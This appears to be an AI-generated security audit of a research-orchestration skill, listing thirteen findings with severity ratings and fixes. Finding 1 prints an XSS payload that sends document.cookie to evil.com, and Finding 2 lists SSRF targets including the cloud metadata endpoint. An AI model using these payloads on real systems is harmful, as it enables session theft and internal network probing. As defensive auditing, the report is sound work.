# Security Review: Claude Deep Research Skill

**Date:** 2026-03-04
**Scope:** Full codebase review of `claude-deep-research-skill`
**Reviewer:** Claude Code Security Analysis
**Severity Scale:** Critical / High / Medium / Low / Informational

---

## Executive Summary

The Claude Deep Research Skill is a well-structured research orchestration tool that relies primarily on Python's standard library and Claude Code's built-in tools. The attack surface is relatively narrow since the skill does not run a web server, does not accept untrusted network input directly, and requires no API keys. However, several security concerns were identified across the categories of **input validation**, **server-side request forgery (SSRF)**, **HTML injection / XSS**, **path traversal**, **deserialization safety**, and **denial of service**. Most findings are Medium severity, reflecting the local-execution context of the tool.

**Summary of Findings:**

| Severity | Count |
|----------|-------|
| Critical | 0 |
| High | 2 |
| Medium | 6 |
| Low | 3 |
| Informational | 3 |

---

## Finding 1: Cross-Site Scripting (XSS) via Unsanitized Content in HTML Reports

**Severity:** High
**File:** `scripts/md_to_html.py` (lines 36-115, 118-139, 199-236)
**Also affects:** `templates/mckinsey_report_template.html`

### Description

The markdown-to-HTML converter inserts source titles, content, and user-provided text directly into HTML output without escaping HTML entities. If any fetched web source contains malicious content (e.g., a page title containing `<script>` tags), this content flows through the pipeline unescaped:

1. Web sources are fetched and their titles/snippets stored in `Source` objects
2. These are incorporated into the markdown report
3. `md_to_html.py` converts markdown to HTML using regex substitutions that do **not** escape `<`, `>`, `&`, or `"`
4. The resulting HTML is opened in the user's browser

Specific vulnerable code paths:

- `_convert_content_section()` — Headers, bold, italic, inline code are substituted but content is never HTML-escaped
- `_convert_bibliography_section()` — Source titles are inserted into `<a>` tag text and `href` attributes without escaping (line 128-130)
- `_convert_tables()` — Cell content inserted into `<td>` and `<th>` without escaping (lines 213-225)

### Attack Scenario

An attacker controlling a web page that appears in search results could craft a title like:
```
<img src=x onerror="fetch('https://evil.com/steal?cookie='+document.cookie)">
```

This title would flow through the research pipeline into the HTML report and execute JavaScript when the user opens the report in their browser.

### Recommended Fix

```python
import html

def _sanitize(text: str) -> str:
    """Escape HTML entities in user/source-provided content."""
    return html.escape(text, quote=True)
```

Apply `_sanitize()` to all content before inserting into HTML tags. For `href` attributes, additionally validate that URLs use `http://` or `https://` schemes only (blocking `javascript:` URIs).

---

## Finding 2: Server-Side Request Forgery (SSRF) in Citation Verification

**Severity:** High
**File:** `scripts/verify_citations.py` (lines 120-176)

### Description

The `verify_doi()` and `verify_url()` methods make HTTP requests to URLs extracted from report content without any validation or restriction:

```python
def verify_url(self, url: str) -> Tuple[bool, str]:
    req = request.Request(url, method='HEAD')
    req.add_header('User-Agent', 'Mozilla/5.0 (Research Citation Verifier)')
    with request.urlopen(req, timeout=10) as response:
        ...
```

An attacker who can influence the content of a research report (e.g., through a maliciously crafted web page that gets included as a source) could embed URLs targeting internal network resources.

### Attack Scenarios

- **Internal network scanning:** URLs like `http://192.168.1.1/admin`, `http://localhost:8080/api/secret`, or `http://169.254.169.254/latest/meta-data/` (cloud metadata endpoint) would be requested by the verification script
- **Port scanning:** Varying port numbers in URLs to discover internal services
- **Internal service exploitation:** Targeting internal APIs that accept HEAD/GET requests for state changes

### Recommended Fix

```python
import ipaddress
import socket

BLOCKED_NETWORKS = [
    ipaddress.ip_network('127.0.0.0/8'),      # Loopback
    ipaddress.ip_network('10.0.0.0/8'),        # Private
    ipaddress.ip_network('172.16.0.0/12'),     # Private
    ipaddress.ip_network('192.168.0.0/16'),    # Private
    ipaddress.ip_network('169.254.0.0/16'),    # Link-local / cloud metadata
    ipaddress.ip_network('::1/128'),           # IPv6 loopback
    ipaddress.ip_network('fc00::/7'),          # IPv6 private
]

def _is_safe_url(url: str) -> bool:
    """Check that URL does not target private/internal networks."""
    parsed = urlparse(url)
    if parsed.scheme not in ('http', 'https'):
        return False
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(parsed.hostname))
        return not any(ip in net for net in BLOCKED_NETWORKS)
    except (socket.gaierror, ValueError):
        return False
```

Call `_is_safe_url()` before making any outbound request in both `verify_doi()` and `verify_url()`.

---

## Finding 3: Unsafe Deserialization of Research State Files

**Severity:** Medium
**File:** `scripts/research_engine.py` (lines 101-119)

### Description

`ResearchState.load()` deserializes JSON from a file path provided via the `--resume` CLI argument. While `json.load()` is safe from arbitrary code execution (unlike `pickle`), the deserialized data is used to construct `Source` objects via `Source(**s)` without validating field types or values:

```python
sources=[Source(**s) for s in data['sources']],
```

A crafted state file could contain:
- Excessively large data (memory exhaustion)
- Unexpected field types causing downstream errors
- URLs pointing to internal resources (chained with SSRF in Finding 2)
- Manipulated `credibility_score` values to bypass quality gates

### Recommended Fix

```python
@classmethod
def load(cls, filepath: Path) -> 'ResearchState':
    with open(filepath, 'r') as f:
        data = json.load(f)

    # Validate structure
    required_keys = {'query', 'mode', 'phase', 'scope', 'plan',
                     'sources', 'findings', 'synthesis', 'critique',
                     'report', 'metadata'}
    if not required_keys.issubset(data.keys()):
        raise ValueError(f"Invalid state file: missing keys {required_keys - data.keys()}")

    # Validate mode and phase are valid enum values
    ResearchMode(data['mode'])  # Raises ValueError if invalid
    ResearchPhase(data['phase'])

    # Validate source fields
    valid_source_keys = {'url', 'title', 'snippet', 'retrieved_at',
                         'credibility_score', 'source_type', 'verification_status'}
    for s in data['sources']:
        if not isinstance(s, dict):
            raise ValueError("Invalid source entry")
        unknown = set(s.keys()) - valid_source_keys
        if unknown:
            raise ValueError(f"Unknown source fields: {unknown}")
        if not isinstance(s.get('credibility_score', 0), (int, float)):
            raise ValueError("credibility_score must be numeric")
        if not 0 <= s.get('credibility_score', 0) <= 100:
            raise ValueError("credibility_score must be 0-100")

    return cls(...)
```

---

## Finding 4: Path Traversal in File Operations

**Severity:** Medium
**Files:** `scripts/research_engine.py` (lines 128-129, 481-486), `scripts/validate_report.py` (lines 275-293), `SKILL.md` (lines 208-214)

### Description

Several file paths are constructed using user-provided input without validation:

1. **Research engine output directory** — fixed to `~/.claude/research_output/` (safe)
2. **Resume state file path** — accepted directly from `--resume` CLI argument (line 562-567):
   ```python
   state_file = Path(args.resume)
   ```
3. **Report validation broken links check** — resolves `./` relative paths from the report (line 284):
   ```python
   full_path = self.report_path.parent / link_path
   ```
   A report containing `[text](../../../../../../etc/passwd)` would check for existence of `/etc/passwd`
4. **SKILL.md folder creation** — uses topic name to create `~/Documents/[TopicName]_Research_[YYYYMMDD]/` directories. Malicious topic names could include `../` sequences

### Recommended Fix

For CLI paths, resolve and validate they stay within expected directories:

```python
def _validate_path(path: Path, allowed_parent: Path) -> Path:
    """Ensure path resolves within allowed parent directory."""
    resolved = path.resolve()
    if not str(resolved).startswith(str(allowed_parent.resolve())):
        raise ValueError(f"Path {path} is outside allowed directory {allowed_parent}")
    return resolved
```

For topic-derived folder names, sanitize to remove path separators:

```python
import re
def _sanitize_folder_name(name: str) -> str:
    return re.sub(r'[^\w\s-]', '', name).strip().replace(' ', '_')
```

---

## Finding 5: Weak Citation ID Generation Using MD5

**Severity:** Medium
**File:** `scripts/citation_manager.py` (line 69)

### Description

Citation IDs are generated using MD5 hashing truncated to 8 hex characters:

```python
citation_id = hashlib.md5(url.encode()).hexdigest()[:8]
```

This has two issues:
1. **MD5 is cryptographically broken** — while collision attacks are not a major threat here, MD5 is deprecated for any security-sensitive use
2. **8-character truncation** — only 32 bits of entropy, making collisions likely at ~65,000 citations (birthday problem). Two different URLs could map to the same citation ID, silently merging distinct sources

### Recommended Fix

```python
import hashlib

citation_id = hashlib.sha256(url.encode()).hexdigest()[:12]
```

Using SHA-256 with 12 hex characters (48 bits) significantly reduces collision probability while maintaining reasonable ID length.

---

## Finding 6: Regex Denial of Service (ReDoS) Potential

**Severity:** Medium
**Files:** `scripts/verify_citations.py` (lines 47-56, 68-70), `scripts/validate_report.py` (lines 64, 149, 159-166)

### Description

Several regular expressions operate on potentially large, attacker-influenced input (report content from web sources). Some patterns use constructs prone to catastrophic backtracking:

```python
# verify_citations.py - Extracts bibliography section
pattern = r'## Bibliography(.*?)(?=##|\Z)'
match = re.search(pattern, self.content, re.DOTALL | re.IGNORECASE)
```

While `.*?` with `re.DOTALL` is generally safe with a clear terminator like `##`, the patterns in `validate_report.py` for truncation detection use broader matches:

```python
(r'comprehensive.*word document that continues', '...')
```

The `comprehensive.*word` pattern with `re.IGNORECASE` could exhibit slow matching on adversarially crafted inputs with many near-matches.

### Recommended Fix

- Use atomic groups or possessive quantifiers where supported
- Set timeouts on regex operations for user-influenced content
- Consider using `re.compile()` with validated patterns and test against adversarial inputs
- For simple substring checks, prefer `str.find()` over regex:

```python
# Instead of regex for simple presence checks:
if 'comprehensive' in content.lower() and 'word document that continues' in content.lower():
    ...
```

---

## Finding 7: Hardcoded Future Year Check Will Become Stale

**Severity:** Medium
**File:** `scripts/verify_citations.py` (lines 209-211)

### Description

The hallucination detection contains a hardcoded year check:

```python
if year > 2025:
    issues.append(f"Future year: {year}")
```

This will produce false positives for legitimate 2026+ citations as time progresses. Similarly:

```python
if year >= 2024 and not entry.get('doi') and not entry.get('url'):
    issues.append("Recent year (2024+) with no verification method")
```

### Recommended Fix

```python
from datetime import datetime

current_year = datetime.now().year

if year > current_year:
    issues.append(f"Future year: {year}")

if year >= current_year - 1 and not entry.get('doi') and not entry.get('url'):
    issues.append(f"Recent year ({year}) with no verification method")
```

---

## Finding 8: No Rate Limiting on External HTTP Requests

**Severity:** Low
**File:** `scripts/verify_citations.py` (lines 315-335)

### Description

The citation verifier iterates through all bibliography entries and makes HTTP requests with only a 0.5-second delay:

```python
for entry in entries:
    result = self.verify_entry(entry)
    results.append(result)
    time.sleep(0.5)
```

Each entry may trigger up to 2 HTTP requests (DOI + URL verification). A report with 75 citations would make up to 150 requests in ~37 seconds. This could:
- Get the user's IP rate-limited or blocked by doi.org
- Trigger abuse detection systems
- Consume bandwidth on metered connections

### Recommended Fix

```python
MAX_CONCURRENT_REQUESTS = 20
REQUEST_DELAY = 1.0  # seconds between batches

for i, entry in enumerate(entries):
    if i >= MAX_CONCURRENT_REQUESTS:
        print(f"  Rate limit: verifying first {MAX_CONCURRENT_REQUESTS} citations only")
        break
    result = self.verify_entry(entry)
    results.append(result)
    time.sleep(REQUEST_DELAY)
```

---

## Finding 9: User-Agent Spoofing in HTTP Requests

**Severity:** Low
**File:** `scripts/verify_citations.py` (line 164)

### Description

The URL verification uses a spoofed User-Agent string:

```python
req.add_header('User-Agent', 'Mozilla/5.0 (Research Citation Verifier)')
```

While this is common practice to avoid bot-detection blocks, it misrepresents the client. Some services may treat this as a terms-of-service violation. The partial `Mozilla/5.0` prefix is intentionally deceptive.

### Recommended Fix

Use an honest, descriptive User-Agent:

```python
req.add_header('User-Agent', 'ClaudeDeepResearch/2.2 (Citation Verifier; +https://github.com/your-repo)')
```

---

## Finding 10: Timezone-Naive Datetime Comparisons

**Severity:** Low
**File:** `scripts/source_evaluator.py` (lines 140-143)

### Description

Recency evaluation compares timezone-aware and timezone-naive datetimes:

```python
pub_date = datetime.fromisoformat(publication_date.replace('Z', '+00:00'))  # tz-aware
age = datetime.now() - pub_date  # datetime.now() is tz-naive
```

This can raise a `TypeError` in Python 3.x when subtracting a tz-aware datetime from a tz-naive one. The broad `except Exception` silently swallows this, defaulting to a score of 50.0.

### Recommended Fix

```python
from datetime import datetime, timezone

pub_date = datetime.fromisoformat(publication_date.replace('Z', '+00:00'))
age = datetime.now(timezone.utc) - pub_date
```

---

## Finding 11: HTML Template Uses No Content Security Policy

**Severity:** Informational
**File:** `templates/mckinsey_report_template.html`

### Description

The HTML template does not include a Content Security Policy (CSP) meta tag. If XSS payloads (Finding 1) bypass sanitization, there is no defense-in-depth to prevent script execution.

### Recommended Fix

Add CSP meta tag to the template `<head>`:

```html
<meta http-equiv="Content-Security-Policy"
      content="default-src 'none'; style-src 'unsafe-inline'; img-src https:;">
```

This blocks all script execution, restricts image loading to HTTPS, and only allows inline styles (needed for the template's `<style>` block).

---

## Finding 12: Continuation State File Contains Full Research Context

**Severity:** Informational
**File:** `SKILL.md` (lines 452-501)

### Description

The auto-continuation protocol writes detailed research context to `~/.claude/research_output/continuation_state_[id].json`, including:
- Full research question
- All findings summaries
- All bibliography entries with URLs
- Quality metrics

This file persists on disk and could contain sensitive research data. The skill does not implement cleanup on failure, only on successful completion.

### Recommended Fix

- Set restrictive file permissions on creation: `os.chmod(filepath, 0o600)`
- Implement cleanup in error/exception handlers, not just on success
- Consider encrypting state files at rest if research topics may be sensitive
- Add a TTL-based cleanup for orphaned state files older than 24 hours

---

## Finding 13: No Input Length Validation on Research Queries

**Severity:** Informational
**File:** `scripts/research_engine.py` (lines 131-149)

### Description

The `initialize_research()` method accepts any string as a query without length validation. An extremely long query string could:
- Consume excessive memory when stored in state
- Generate excessively long search queries
- Cause unexpected behavior in downstream tools

### Recommended Fix

```python
MAX_QUERY_LENGTH = 2000

def initialize_research(self, query: str) -> ResearchState:
    if len(query) > MAX_QUERY_LENGTH:
        raise ValueError(f"Query exceeds maximum length of {MAX_QUERY_LENGTH} characters")
    ...
```

---

## Autonomy Considerations

The skill's **AUTONOMY PRINCIPLE** (SKILL.md line 54) is well-designed for usability but has security implications:

1. **Positive:** The skill does not execute arbitrary shell commands from web-sourced content
2. **Positive:** No API keys or credentials are stored or transmitted
3. **Positive:** All tools used (WebSearch, WebFetch) are sandboxed by Claude Code's permission system
4. **Concern:** The autonomous spawning of continuation agents (SKILL.md lines 503-553) creates a chain of execution that could amplify any single vulnerability across multiple agent invocations
5. **Concern:** The skill auto-opens HTML files in the browser (`open [html_path]`), which is the delivery mechanism for any XSS payloads from Finding 1

**Recommendation:** The autonomous operation model is sound for its intended purpose. The primary hardening needed is **output sanitization** (Finding 1) since that is the point where externally-sourced data reaches the user's browser.

---

## Summary of Recommended Actions

### Priority 1 (Address Before Production Use)
| # | Finding | Fix |
|---|---------|-----|
| 1 | XSS in HTML reports | Add `html.escape()` to all content in `md_to_html.py` |
| 2 | SSRF in citation verifier | Add URL validation blocking private/internal networks |
| 11 | No CSP in HTML template | Add Content-Security-Policy meta tag |

### Priority 2 (Address Soon)
| # | Finding | Fix |
|---|---------|-----|
| 3 | Unsafe state deserialization | Add schema validation to `ResearchState.load()` |
| 4 | Path traversal | Validate and sanitize all file paths |
| 7 | Hardcoded year check | Use `datetime.now().year` dynamically |

### Priority 3 (Address When Convenient)
| # | Finding | Fix |
|---|---------|-----|
| 5 | Weak citation IDs (MD5) | Switch to SHA-256 with longer truncation |
| 6 | ReDoS potential | Use simpler string checks where possible |
| 8 | No rate limiting | Cap verification requests and increase delay |
| 9 | User-Agent spoofing | Use honest User-Agent string |
| 10 | Timezone mismatch | Use `datetime.now(timezone.utc)` |
| 12 | State file persistence | Add permissions and cleanup |
| 13 | No query length limit | Add max length validation |

---

## Conclusion

The Claude Deep Research Skill has a **low overall risk profile** due to its local-execution model, lack of credentials, and reliance on Claude Code's sandboxed tool infrastructure. The two High-severity findings (XSS and SSRF) are the most important to address, as they could be exploited by malicious content encountered during the research process. The remaining findings represent defense-in-depth improvements that would harden the skill against edge cases and future attack vectors.

The skill is **safe for autonomous operation** once the Priority 1 fixes are applied, as the autonomous execution model does not introduce additional attack surface beyond what is already present in the individual components.
